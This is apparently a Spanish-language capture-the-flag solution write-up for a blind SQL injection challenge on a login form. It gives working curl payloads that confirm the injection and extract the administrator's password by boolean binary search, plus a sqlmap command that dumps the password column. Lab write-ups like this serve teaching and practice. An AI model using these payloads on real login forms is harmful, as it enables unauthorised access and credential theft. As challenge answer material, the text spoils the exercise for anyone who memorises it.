# Solución: Blind SQLi

## Vector de ataque

El formulario de login (`POST /`) construye su consulta SQL concatenando `username` y `password`. Los
errores de SQL no se muestran y la página solo dice `Login successful!` (200) o `Invalid username or
password.` (401): es una inyección SQL ciega booleana. La contraseña del administrador es la flag.

## Herramientas

- `curl`, un script corto (Python con `requests`) o `sqlmap`

## Pasos

### 1. Confirmar la inyección

```bash
curl -s -d "username=admin'--&password=x" http://OBJETIVO/        # Login successful!
curl -s -d "username=admin' AND 1=2--&password=x" http://OBJETIVO/ # Invalid ...
```

### 2. Hacer preguntas de sí o no sobre la contraseña

```bash
# Longitud
curl -s -d "username=admin' AND length(password)>20--&password=x" http://OBJETIVO/
# Carácter i (búsqueda binaria sobre su código)
curl -s -d "username=admin' AND unicode(substr(password,1,1))>64--&password=x" http://OBJETIVO/
```

Repite para cada posición (unas 7 peticiones por carácter con búsqueda binaria) o deja que lo haga una
herramienta:

```bash
sqlmap -u http://OBJETIVO/ --data "username=admin&password=x" -p username --technique=B \
       --dbms=sqlite -T users -C password --dump --batch
```

## La flag

Es la contraseña del administrador. Se genera para cada instancia del reto, así que tiene la forma
`CTF{Bl1nd_SQl_1nj3ct10n_<16 caracteres hexadecimales>}` y es distinta de la de otros jugadores.
